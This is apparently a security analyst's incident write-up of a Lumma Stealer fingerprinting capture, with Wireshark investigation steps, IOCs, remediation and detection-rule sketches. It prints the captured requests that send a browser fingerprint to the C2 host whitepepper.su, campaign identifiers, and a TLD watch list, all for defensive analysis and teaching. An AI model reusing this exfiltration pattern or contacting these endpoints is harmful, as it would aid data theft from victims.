# Case 06 — Lumma Stealer: browser fingerprinting and exfiltration

| | |
|---|---|
| **Case ID** | 06 |
| **Analyst** | Malaka |
| **Date of analysis** | 2027-01-02 |
| **Incident date** | 2026-01-27 |
| **Capture window (UTC)** | 2026-01-27 23:04:03 → 23:14:27 (10m 23s) |
| **Affected host** | 10.1.21.58 / DESKTOP-ES9F3ML |
| **Affected user** | WIN11OFFICE\gwyatt (Gabriel Wyatt) |
| **Classification** | True positive — confirmed infostealer activity |
| **Severity** | High |
| **Status** | Closed — credential reset and host rebuild recommended |
| **Source** | malware-traffic-analysis.net, 2026-01-31 ("Lumma in the Room-ah!") |

---

## 1. Summary

A Suricata signature fired for Lumma Stealer victim fingerprinting from a
workstation on the WIN11OFFICE domain to 153.92.1.49 over TCP/80. The capture
confirms the alert and shows exactly what the signature was named for.

At 23:05:39 UTC the host requested `/api/set_agent` from **whitepepper.su**,
which resolves to the alerted address. The server did not return malware. It
returned an HTML page containing JavaScript whose only purpose is to profile the
machine: screen resolution, CPU core count, WebGL vendor and renderer string, a
rendered canvas fingerprint, audio sample rate, installed fonts, plugins,
language and network characteristics. One second later the host POSTed 8,023
bytes of that profile back to the same URL with `&act=log` appended, and the
script then redirected the page to `about:blank` so nothing remained on screen.

This is the fingerprinting stage, not the theft stage. Lumma profiles a host
first so the operator can decide whether it is worth stealing from and can
recognise the same machine again later. A canvas fingerprint survives a cleared
cookie jar and a changed IP address.

A second, unexplained observation is recorded in §4.7: the capture contains
2,538 SAMR and 4,594 LSA packets from the same host to the domain controller in
ten minutes — two orders of magnitude more than any other case in this casebook.
That is noted as a lead, not a conclusion.

---

## 2. Alert

> **ET MALWARE Lumma Stealer Victim Fingerprinting Activity**
> Source 153.92.1.49, TCP port 80, 2026-01-27 23:05 UTC.

---

## 3. Triage decision

Escalated. The signature names a specific malware family, a specific address and
a specific behaviour, all three of which are checkable in the capture.

---

## 4. Investigation

### 4.1 Establish capture scope

`Statistics → Capture File Properties`, with `View → Time Display Format → UTC`
set first. The dialog itself reports local time (UTC+05:30), so the displayed
2026-01-28 04:34 converts to the UTC window below — the local date is a day
ahead of the real one.

| | |
|---|---|
| First packet | 2026-01-27 23:04:03 UTC |
| Last packet | 2026-01-27 23:14:27 UTC |
| Elapsed | 10m 23s |
| Packets | 51,181 |
| Bytes | 26,423,689 |

The capture begins 57 seconds before the alert time. It is the right capture.

Ten minutes is the shortest window in this casebook, and that fits the malware
class. A RAT stays for months. An infostealer arrives, takes what it wants and
leaves.

![Capture File Properties — 10 minutes, starting just before the alert](images/case-06/01-capture-properties.png)

*Capture File Properties — 10 minutes, starting just before the alert*

### 4.2 Find the anomaly

`Statistics → Protocol Hierarchy`

| Protocol | % Packets | % Bytes | Packets |
|---|---|---|---|
| TLS | 17.8 | 68.4 | 9,113 |
| **SMB2** | **43.6** | **12.7** | **22,301** |
| DCE/RPC | 17.4 | 4.2 | 8,902 |
| — Local Security Authority | 9.0 | 1.8 | 4,594 |
| — SAMR | 5.0 | 0.8 | 2,538 |
| — Malformed Packet | 1.5 | 0.0 | 749 |
| HTTP | 0.0 | 0.0 | **16** |

The mismatch here runs the opposite way to the earlier cases. In cases 02 to 05
the anomalous row carried a large share of bytes on few packets — a file moving.
Here SMB2 carries **43.6% of packets but only 12.7% of bytes**: a very large
number of very small requests.

Many small requests means something is asking the same kind of question over and
over. That is enumeration, not transfer.

HTTP is almost nothing — 16 packets, 0.0% of the capture. But the alert's
indicator lives in those 16 packets, so both rows need following.

![Protocol Hierarchy — SMB2 is 43.6% of packets but only 12.7% of bytes](images/case-06/02-protocol-hierarchy.png)

*Protocol Hierarchy — SMB2 is 43.6% of packets but only 12.7% of bytes*

### 4.3 Identify the host

```
dhcp
```

Four packets — a complete Discover / Offer / Request / ACK exchange, and only one
client, so there is no risk of reading the wrong lease here.

```
Client MAC address:              Intel_c8:0e:f2 (00:21:5d:c8:0e:f2)
Option (50) Requested IP:        10.1.21.58
Option (12) Host Name:           DESKTOP-ES9F3ML
Option (54) DHCP Server:         10.1.21.1
```

Note that the DHCP server here is 10.1.21.1, the gateway — not the domain
controller, which served DHCP in the earlier cases. Not significant, but worth
reading rather than assuming.

![DHCP Request — MAC, IP and host name in one packet](images/case-06/03-dhcp-request.png)

*DHCP Request — MAC, IP and host name in one packet*

### 4.4 Identify the user

```
kerberos.CNameString
```

Nine packets. Expanding `as-req → req-body → cname`:

```
cname
  name-type: kRB5-NT-PRINCIPAL (1)
  cname-string: 1 item
    CNameString: gwyatt
realm: WIN11OFFICE
```

![Kerberos AS-REQ — account gwyatt in realm WIN11OFFICE](images/case-06/04-kerberos-cname.png)

*Kerberos AS-REQ — account gwyatt in realm WIN11OFFICE*

### 4.5 Recover the full name

```
samr
```

2,538 packets — too many to scroll. Searched directly instead, inferring the
surname from the account name:

`Ctrl+F` → **Packet bytes** → **String** → **Narrow & Wide** ☑ → `Wyatt`

The second dropdown must be set to String *first*; while it reads "Display
filter" the other two controls stay disabled. Narrow & Wide is required because
Windows stores these strings as UTF-16, so an ASCII-only search finds nothing.

Frame 39766, a `QueryUserInfo` response at 23:06:14:

```
Account Name: gwyatt
Full Name:
  Name Len:  26
  Name Size: 26
  Actual Count: 13
  Full Name: Gabriel Wyatt
```

![SAMR QueryUserInfo response — Full Name: Gabriel Wyatt](images/case-06/05-samr-fullname.png)

*SAMR QueryUserInfo response — Full Name: Gabriel Wyatt*

### 4.6 Resolve the alerted address to a domain

The alert gave an IP address. An IP address is a poor indicator on its own: one
server can host many sites, blocking it can take down unrelated services, and
operators rotate addresses far more often than they rotate domains. The domain is
what goes on a blocklist and what finds other victims in DNS logs.

```
ip.addr == 153.92.1.49
```

Wireshark did not offer `Follow → HTTP Stream` on these packets, so
`Follow → TCP Stream` was used instead — it works on any TCP conversation and
shows the raw bytes, headers included.

```
GET /api/set_agent?id=3BF67EC05320C5729578BE4C0ADF174C&token=842e2802df0f0a06b4ed51f12f4387e761523b&description=&agent=Chrome HTTP/1.1
Host: whitepepper.su
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36

HTTP/1.1 200 OK
Server: nginx/1.29.1
Date: Tue, 27 Jan 2026 23:05:39 GMT
Content-Type: text/html; charset=UTF-8
```

**`whitepepper.su`** — the answer, and the indicator worth keeping.

`.su` is the Soviet Union country code. The country no longer exists; the TLD
does, registration is cheap and enforcement is weak, and it is heavily
over-represented in malware infrastructure.

The server `Date` header reads 23:05:39 GMT, matching the alert time exactly.

### 4.7 What the server returned

The response body is not malware. It is an HTML page containing JavaScript that
profiles the machine it runs on:

| Collected | Value observed |
|---|---|
| Platform, user agent, languages | Win32, Chrome 144, en-US |
| CPU cores (`hardwareConcurrency`) | 12 |
| Screen | 1920 × 1080, colour depth 24 |
| **WebGL renderer** | `ANGLE (AMD, AMD Radeon R9 200 Series (0x0000679A) Direct3D11 vs_5_0 ps_5_0, D3D11)` |
| **Canvas fingerprint** | 300 × 150 PNG rendered in-browser, returned base64 |
| Audio | sample rate 48000, max channels 2 |
| Fonts | 14 common fonts probed |
| Plugins, WebRTC, network | PDF viewers, connection type 4g, rtt 100, downlink 1.55 |

One second later the host returns all of it:

```
POST /api/set_agent?id=3BF67EC...&token=842e28...&agent=Chrome&act=log HTTP/1.1
Host: whitepepper.su
Content-Length: 8023
Content-Type: application/x-www-form-urlencoded
Origin: http://whitepepper.su
```

and the script ends with:

```javascript
.then(() => window.location.href = "about:blank");
```

The page blanks itself after sending, so the user sees nothing.

**Why fingerprinting rather than theft.** A cookie can be deleted and an IP
address changes. A canvas fingerprint is produced by the GPU, driver, font set
and OS working together, so the same machine renders the same image every time.
Combined with the WebGL renderer string, the core count and the screen geometry,
it identifies this host across sessions. The operator uses it to recognise
returning victims, to deduplicate their victim list, and to decide whether a host
is worth a second stage.

This is precisely the behaviour the signature is named for, which makes the alert
a textbook true positive.

**The User-Agent is genuine.** In case 03 the malware forged a User-Agent and
chose an implausibly old Firefox, which was itself the tell. Here the string is a
real, current Chrome — because the code really is running in Chrome. User-Agent
analysis finds nothing in this case.

### 4.8 An error message the server should not have returned

The final server response in the stream is not HTML:

```
cant open archive 172.56.88.98-038485b1855ec7a1ba5bbda042ad17a1.zip
```

An unhandled server-side error, returned to the client. It leaks two things: the
operator stores collected victim data as ZIP archives, and the naming scheme is
`<victim-ip>-<hash>.zip`. The address `172.56.88.98` is not part of this network
and is most likely another victim.

Worth recording. It is not actionable on its own, but it describes how the
backend is organised, and a second address appearing in an operator's storage
path is a lead.

### 4.9 Unexplained SAMR and LSA volume

Returning to the Protocol Hierarchy anomaly from §4.2.

| Case | SAMR packets | Capture length |
|---|---|---|
| 03 | 200 | 14m |
| 04 | 200 | 21m |
| 05 | 44 | 2h 05m |
| **06** | **2,538** | **10m** |

Plus 4,594 Local Security Authority packets and 749 malformed packets, all
between 10.1.21.58 and the domain controller on port 445.

The timestamps are the striking part:

```
23:04:24.275998
23:04:24.276275
23:04:24.276650
23:04:24.277186
23:04:24.277347
...
```

Thousands of requests per second. No human and no interactive application
generates that pattern; it is a tool working through a list.

Querying every user and group in a domain is what an operator does immediately
after gaining a foothold, to find out who exists and who has privilege. It is
also, in principle, something a misconfigured management or inventory tool could
do.

**This is recorded as a lead, not a finding.** The capture shows the volume and
the timing, and it is far outside the baseline set by the other five cases. It
does not show which process produced it, and the first burst at 23:04:24 precedes
the Lumma activity at 23:05:39 rather than following it. Establishing whether it
is attacker enumeration or a noisy legitimate tool needs endpoint telemetry this
case does not have.

![SAMR traffic to the domain controller — thousands of requests per second](images/case-06/06-samr-volume.png)

*SAMR traffic to the domain controller — thousands of requests per second*

---

## 5. Timeline (UTC)

| Time | Event |
|---|---|
| 23:04:03 | Capture begins |
| 23:04:03.9 | DHCP exchange — 10.1.21.58 / DESKTOP-ES9F3ML |
| **23:04:24.27** | **SAMR and LSA burst to 10.1.21.2 begins — thousands of requests per second** |
| **23:05:39** | **GET `whitepepper.su/api/set_agent` — fingerprinting page served** |
| **23:05:40.6** | **POST of 8,023-byte fingerprint to the same URL with `&act=log`** |
| 23:05:40 | Server returns the `cant open archive 172.56.88.98-…zip` error |
| 23:05:40 | Page redirects itself to `about:blank` |
| 23:06:14 | Further SAMR `QueryUserInfo` activity, including the record for `gwyatt` |
| 23:14:27 | Capture ends |

### Reading the timeline

**One second** separates the fingerprinting script arriving and the profile being
sent back. That is machine speed — no user involvement between the two.

**The SAMR burst comes first.** Whatever produced it started 75 seconds before the
Lumma request. If the two are related, the enumeration is not a consequence of
the fingerprinting. If they are unrelated, the capture contains two separate
problems. The evidence here does not settle it.

---

## 6. Evidence

| Item | Value |
|---|---|
| Capture file | `2026-01-31-traffic-analysis-exercise.pcap` |
| SHA-256 | `f755444d0b6eac847e07b73dea0774084b232d8577f536547a12f39b959d7833` |
| SHA-1 | `3c97dcb124fb4b7f21b82bf6c356640d9528e4f4` |
| Size | 27 MB (26,423,689 bytes) |
| Packets | 51,181 |
| Stored at | `~/evidence/case-06/` (outside the repository) |

### Host

```
IP         10.1.21.58
MAC        00:21:5d:c8:0e:f2   (Intel)
Host name  DESKTOP-ES9F3ML
User       gwyatt — Gabriel Wyatt
Domain     WIN11OFFICE / win11office.com
DC         10.1.21.2  (WIN-LU4L24X3UB7)
Gateway    10.1.21.1  (also the DHCP server)
```

### Indicators of compromise

```
whitepepper[.]su                 Lumma C2 / fingerprinting endpoint
153.92.1[.]49                    resolves to the above
hxxp://whitepepper[.]su/api/set_agent
nginx/1.29.1                     server banner
172.56.88[.]98                   leaked in a server error; likely another victim
```

### Request parameters

```
id=3BF67EC05320C5729578BE4C0ADF174C
token=842e2802df0f0a06b4ed51f12f4387e761523b
agent=Chrome
act=log                          appended on the exfiltration POST
```

The `id` and `token` are campaign or build identifiers. They are useful for
hunting: the same pair appearing on another host means the same build reached it.

### Durable signatures

```
URI path        /api/set_agent
Parameters      id= and token= together with agent= and act=log
Sequence        GET returning HTML+JS, then a POST of several KB to the same URI
                within ~1 second, form-urlencoded
```

---

## 7. ATT&CK mapping

| Tactic | Technique | Evidence |
|---|---|---|
| Discovery | T1082 — System Information Discovery | screen, CPU count, GPU, audio, fonts, plugins |
| Discovery | T1592 — Gather Victim Host Information | the full fingerprint payload |
| Collection | T1119 — Automated Collection | JavaScript gathers everything without user action |
| Exfiltration | T1041 — Exfiltration Over C2 Channel | 8,023-byte POST to the same endpoint |
| Command and Control | T1071.001 — Application Layer Protocol: Web Protocols | HTTP over TCP/80 |
| Defense Evasion | T1070 — Indicator Removal | `window.location.href = "about:blank"` clears the page |
| Discovery | T1087.002 — Account Discovery: Domain Account | SAMR and LSA volume — **suspected, see §4.9** |

---

## 8. Impact

Confirmed:

- A complete hardware and browser fingerprint of DESKTOP-ES9F3ML was sent to an
  attacker-controlled host. The canvas fingerprint and WebGL renderer string
  identify this specific machine and will continue to do so after a cookie clear
  or an IP change.
- The operator has a campaign `id` and `token` associated with this host, so the
  host is in their victim list.
- The exchange completed successfully: the server returned 200 to the POST.

Not confirmed from network evidence:

- **Whether credentials were stolen.** Lumma's primary purpose is taking browser
  passwords, cookies, session tokens and wallet files. This capture shows only
  the fingerprinting stage. Either the theft happened outside the ten-minute
  window, or it happened inside the TLS traffic, which is 68% of the bytes here
  and cannot be read.
- **What caused the SAMR and LSA volume** (§4.9).
- **How the host was infected.** The capture starts with the fingerprinting
  request already imminent; the delivery is not in it.

Because the theft stage cannot be ruled out, `gwyatt` should be treated as having
had credentials exposed.

---

## 9. Containment and remediation

**Immediate**

1. Isolate 10.1.21.58 from the network.
2. Reset the password for `gwyatt` and revoke Kerberos tickets. Treat any
   credential saved in that browser profile as compromised — this includes saved
   passwords for third-party sites, not just domain credentials.
3. **Invalidate the user's active sessions.** Infostealers take session cookies,
   and a stolen session token works without the password, so a password reset
   alone is not sufficient.
4. Block `whitepepper.su` at the DNS resolver and web proxy. Block the domain,
   not the IP.

**Investigation**

5. Search DNS logs across the estate for `whitepepper.su` and for the `id` and
   `token` values — either would identify a second victim.
6. Determine what produced the SAMR and LSA volume (§4.9). Start with process
   creation logs on 10.1.21.58 around 23:04:24.
7. Establish how the host was infected. The capture does not contain the
   delivery, so this needs browser history and endpoint logs.

**Recovery**

8. Rebuild the host. An infostealer's footprint is small and the browser profile
   cannot be trusted afterwards.

---

## 10. Detection gap

The Suricata signature fired correctly here, so this is a case where detection
worked. The gaps are in what would *not* have been caught.

**1. The signature is campaign-specific**

`ET MALWARE Lumma Stealer Victim Fingerprinting Activity` matches this family's
current pattern. Change the URI path and it stops matching. The behaviour is more
durable than the path:

```
Alert when: HTTP GET returns text/html containing canvas/WebGL fingerprinting calls
            AND the same host POSTs >4 KB form-urlencoded data
            to the same URI within 5 seconds
```

A legitimate site does not normally collect a canvas fingerprint and ship it back
within a second of the page loading.

**2. Low-reputation TLD**

`.su` belongs in the same rule written for case 04's `.cfd`. One shared rule now
covers two cases:

```
Alert when: DNS query for a domain ending in
            .su .cfd .sbs .cyou .icu .top .rest .click .lol .bond
```

Hunting signal rather than a blocking one, and much stronger paired with
domain-age enrichment.

**3. Plaintext HTTP to an external host**

This whole exchange ran over TCP/80 in clear. In an estate where normal browsing
is HTTPS, plain HTTP to an external address is itself worth flagging — it would
have caught this regardless of the payload.

**4. SAMR and LSA enumeration volume**

No rule in this casebook covers it, and nothing alerted on it. Whether or not
this instance turns out to be malicious, a workstation issuing thousands of SAMR
queries to a domain controller in seconds is worth an alert:

```
Alert when: SAMR or LSA requests from one non-server host to a DC
            exceed 200 in 60 seconds
```

This needs a baseline first — some management tools are legitimately noisy — but
the threshold is not hard to set, because normal workstations sit near zero.

**Recorded as a new rule to write.** It is the first detection idea in this
casebook to come from a lead rather than from a confirmed finding.

---

## 11. Lessons learned

**The mismatch can run either way.** Every earlier case had an anomalous row with
few packets and many bytes — something being transferred. Here it was many
packets and few bytes — something being enumerated. The Protocol Hierarchy method
works the same either way, but only if the rule is read as "the two percentages
disagree" rather than "look for large bytes".

**The smallest protocol held the answer.** HTTP was 16 packets out of 51,181 —
0.03% of the capture. The entire alert, the C2 domain and the exfiltration were
inside those 16 packets. Volume is not importance.

**Use TCP Stream when HTTP Stream is not offered.** Wireshark only offers
`Follow → HTTP Stream` when it has dissected the conversation as HTTP. TCP Stream
works on any TCP conversation and shows the same bytes. Losing time to this was
avoidable.

**An IP is not an indicator; a domain is.** The alert supplied 153.92.1.49. On its
own that is nearly useless for blocking or hunting. One `Host:` header turned it
into `whitepepper.su`, which can be blocked safely and searched for in DNS logs
across the estate.

**User-Agent analysis has limits.** Case 03's forged, years-out-of-date Firefox
string was the giveaway. Here the User-Agent is a genuine current Chrome, because
the malicious code is running inside a real browser. A technique that worked
perfectly one case earlier found nothing here.

**Error messages are evidence.** `cant open archive 172.56.88.98-….zip` was the
operator's bug, not their intent, and it described their backend storage scheme
and exposed another address. Read server responses that are not what the protocol
expects.

**Record leads as leads.** The SAMR volume is the most unusual thing in this
capture and it has no explanation. Writing it up honestly as unexplained, with
the evidence and the reason it cannot be resolved here, is more useful than
either silently dropping it or claiming it as confirmed enumeration.

**Open item:** §4.9 is unresolved and needs endpoint telemetry. §10 rule 4 should
be written once a baseline exists.
